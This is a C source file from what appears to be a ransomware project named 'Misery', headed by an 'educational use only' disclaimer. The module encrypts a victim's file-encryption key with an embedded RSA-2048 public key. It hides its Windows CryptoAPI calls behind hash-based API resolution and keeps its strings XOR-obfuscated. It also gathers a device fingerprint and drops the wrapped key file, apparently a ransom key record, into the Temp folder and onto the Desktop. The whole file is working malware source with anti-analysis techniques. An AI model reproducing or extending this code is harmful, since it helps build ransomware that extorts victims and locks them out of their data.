/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "rsa_wrap.h"
#include "device_info.h"
#include "resolver.h"
#include "strenc.h"
#include "../misery_config.h"
#include <stdio.h>
#include <string.h>
#include <shlobj.h>

typedef BOOL (WINAPI *tCryptAcquireContextA)(
    HCRYPTPROV*, LPCSTR, LPCSTR, DWORD, DWORD);
typedef BOOL (WINAPI *tCryptImportKey)(
    HCRYPTPROV, const BYTE*, DWORD, HCRYPTKEY, DWORD, HCRYPTKEY*);
typedef BOOL (WINAPI *tCryptEncrypt)(
    HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*, DWORD);
typedef BOOL (WINAPI *tCryptDestroyKey)(HCRYPTKEY);
typedef BOOL (WINAPI *tCryptReleaseContext)(HCRYPTPROV, DWORD);
typedef DWORD (WINAPI *tGetTempPathA)(DWORD, LPSTR);
typedef HRESULT (WINAPI *tSHGetFolderPathA)(HWND, int, HANDLE, DWORD, LPSTR);

/*
 * RSA-2048 public key in Microsoft PUBLICKEYBLOB format.
 * Generate yours:
 *   openssl genrsa -out private.pem 2048
 *   openssl rsa -in private.pem -pubout -out public.pem
 *   python3 tools/pem2blob.py public.pem
 * Then paste the output here, replacing the placeholder below.
 */
#include "rsa_pubkey_blob.h"

static const BYTE rw_keyfilename[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42, 0xEC, 0x3D, 0xC9, 0x58 };
static const BYTE rw_keyhdr[] = { 0x8A, 0x16, 0xEF, 0x78, 0xE2, 0x75, 0x81, 0x0A, 0xFE, 0x6B, 0x96, 0x1D, 0xE3, 0x1B, 0x89, 0x1D, 0xFE, 0x1B, 0x86, 0x19, 0xF3, 0x7A, 0xE2, 0x75, 0x8A, 0x16, 0xC8 };
static const BYTE rw_keyftr[] = { 0xE3, 0x74, 0xE2, 0x16, 0xE8, 0x6F, 0xE2, 0x1C, 0xE2, 0x77, 0x87, 0x0C, 0xE2, 0x1B, 0xEF, 0x78, 0xF5, 0x7E, 0x81, 0x17, 0xF1, 0x7E, 0x90, 0x01, 0x87, 0x69, 0x87, 0x09, 0xF2, 0x72, 0x90, 0x1D, 0xE3 };
static const BYTE rw_fmt_magic[] = { 0xEA, 0x7A, 0x85, 0x11, 0xE4, 0x1B, 0xF8, 0x78, 0x82, 0x0B, 0xFA, 0x34, 0xFF, 0x31 };
static const BYTE rw_fmt_salt[] = { 0xF4, 0x7A, 0x8E, 0x0C, 0x87, 0x1B, 0xF8, 0x78 };
static const BYTE rw_fmt_key[] = { 0xEC, 0x7E, 0x9B, 0x78, 0x87, 0x1B, 0xF8, 0x78 };
static const BYTE rw_fmt_hex[] = { 0x82, 0x0B, 0xF0, 0x00 };

static FARPROC RsaResolveAdv(DWORD hash) {
    return RslrResolve(H_MOD_ADVAPI32, hash);
}

static bool RsaEncryptKey(const BYTE *rawKey, DWORD keyLen,
                          BYTE *outEncrypted, DWORD *outLen) {
    tCryptAcquireContextA pAcquire = (tCryptAcquireContextA)(void *)RsaResolveAdv(
        H_FN_CRYPTACQUIRECONTEXTA);
    tCryptImportKey pImport = (tCryptImportKey)(void *)RsaResolveAdv(
        H_FN_CRYPTIMPORTKEY);
    tCryptEncrypt pEncrypt = (tCryptEncrypt)(void *)RsaResolveAdv(
        H_FN_CRYPTENCRYPT);
    tCryptDestroyKey pDestroy = (tCryptDestroyKey)(void *)RsaResolveAdv(
        H_FN_CRYPTDESTROYKEY);
    tCryptReleaseContext pRelease = (tCryptReleaseContext)(void *)RsaResolveAdv(
        H_FN_CRYPTRELEASECONTEXT);

    if (!pAcquire || !pImport || !pEncrypt || !pDestroy || !pRelease) {
        MiseryLog(MISERY_LOG_ERROR, "RSA: Failed to resolve CryptoAPI functions");
        return false;
    }

    bool result = false;
    HCRYPTPROV hProv = 0;
    HCRYPTKEY hPubKey = 0;

    if (!pAcquire(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        MiseryLog(MISERY_LOG_ERROR, "RSA: CryptAcquireContext failed");
        return false;
    }

    if (!pImport(hProv, g_rsa_pubkey_blob, RSA_PUBKEY_BLOB_LEN, 0, 0, &hPubKey)) {
        MiseryLog(MISERY_LOG_ERROR, "RSA: CryptImportKey failed");
        goto cleanup;
    }

    memcpy(outEncrypted, rawKey, keyLen);
    *outLen = keyLen;
    DWORD bufSize = RSA_WRAPPED_KEY_LEN;

    if (!pEncrypt(hPubKey, 0, TRUE, CRYPT_OAEP, outEncrypted, outLen, bufSize)) {
        MiseryLog(MISERY_LOG_ERROR, "RSA: CryptEncrypt failed (err=%lu)",
                  GetLastError());
        goto cleanup;
    }

    result = true;

cleanup:
    if (hPubKey) pDestroy(hPubKey);
    if (hProv)   pRelease(hProv, 0);
    return result;
}

static bool WriteKeyFile(const char *path, const RSA_KEY_BLOB *blob,
                         const char *deviceInfo) {
    FILE *f = fopen(path, "rb");
    bool exists = (f != NULL);
    if (f) fclose(f);

    char finalPath[MAX_PATH * 2];
    if (exists) {
        snprintf(finalPath, sizeof(finalPath), "%s.new", path);
        MiseryLog(MISERY_LOG_INFO, "RSA: Key file exists at %s, saving as %s.new",
                  path, path);
    } else {
        snprintf(finalPath, sizeof(finalPath), "%s", path);
    }

    f = fopen(finalPath, "w");
    if (!f) return false;

    fputs(deviceInfo, f);

    char hdr[32];
    SeDec(hdr, rw_keyhdr, sizeof(rw_keyhdr));
    fputs(hdr, f);
    SecureZeroMemory(hdr, sizeof(hdr));

    char fmt_m[16], fmt_s[12], fmt_k[12], fmt_x[8];
    SeDec(fmt_m, rw_fmt_magic, sizeof(rw_fmt_magic));
    SeDec(fmt_s, rw_fmt_salt, sizeof(rw_fmt_salt));
    SeDec(fmt_k, rw_fmt_key, sizeof(rw_fmt_key));
    SeDec(fmt_x, rw_fmt_hex, sizeof(rw_fmt_hex));

    fprintf(f, fmt_m, (unsigned long)blob->magic);

    fputs(fmt_s, f);
    for (int i = 0; i < 16; i++) fprintf(f, fmt_x, blob->salt[i]);
    fputc('\n', f);

    fputs(fmt_k, f);
    for (int i = 0; i < RSA_WRAPPED_KEY_LEN; i++) fprintf(f, fmt_x, blob->wrappedKey[i]);
    fputc('\n', f);

    SecureZeroMemory(fmt_m, sizeof(fmt_m));
    SecureZeroMemory(fmt_s, sizeof(fmt_s));
    SecureZeroMemory(fmt_k, sizeof(fmt_k));
    SecureZeroMemory(fmt_x, sizeof(fmt_x));

    char ftr[48];
    SeDec(ftr, rw_keyftr, sizeof(rw_keyftr));
    char sep[50];
    memset(sep, '=', 48);
    sep[48] = '\n';
    sep[49] = '\0';
    fputc('\n', f);
    fputs(sep, f);
    fprintf(f, "       %s\n", ftr);
    fputs(sep, f);
    SecureZeroMemory(ftr, sizeof(ftr));
    SecureZeroMemory(sep, sizeof(sep));

    fclose(f);
    MiseryLog(MISERY_LOG_INFO, "RSA: Key file saved to: %s", finalPath);
    return true;
}

bool RsaWrapAndSaveKey(const BYTE *rawKey, DWORD keyLen, const BYTE *salt) {
    RSA_KEY_BLOB blob;
    memset(&blob, 0, sizeof(blob));
    blob.magic = RSA_BLOB_MAGIC;
    memcpy(blob.salt, salt, SALT_SIZE);

    DWORD encLen = 0;
    if (!RsaEncryptKey(rawKey, keyLen, blob.wrappedKey, &encLen)) {
        MiseryLog(MISERY_LOG_ERROR, "RSA: Key wrapping failed");
        return false;
    }

    char deviceInfo[16384];
    CollectDeviceFingerprint(deviceInfo, sizeof(deviceInfo));

    int savedCount = 0;

    tGetTempPathA pGetTemp = (tGetTempPathA)(void *)RslrResolve(
        H_MOD_KERNEL32, H_FN_GETTEMPPATHA);
    tSHGetFolderPathA pShGetPath = (tSHGetFolderPathA)(void *)RslrResolve(
        H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);

    char kfn[16];
    SeDec(kfn, rw_keyfilename, sizeof(rw_keyfilename));

    char tempPath[MAX_PATH];
    if (pGetTemp && pGetTemp(MAX_PATH, tempPath)) {
        char keyPath[MAX_PATH * 2];
        snprintf(keyPath, sizeof(keyPath), "%s%s", tempPath, kfn);
        if (WriteKeyFile(keyPath, &blob, deviceInfo)) savedCount++;
    }

    char desktop[MAX_PATH];
    if (pShGetPath &&
        pShGetPath(NULL, CSIDL_DESKTOP, NULL, 0, desktop) == S_OK) {
        char keyPath[MAX_PATH * 2];
        snprintf(keyPath, sizeof(keyPath), "%s\\%s", desktop, kfn);
        if (WriteKeyFile(keyPath, &blob, deviceInfo)) savedCount++;
    }

    SecureZeroMemory(kfn, sizeof(kfn));
    SecureZeroMemory(&blob, sizeof(blob));
    SecureZeroMemory(deviceInfo, sizeof(deviceInfo));
    return savedCount > 0;
}
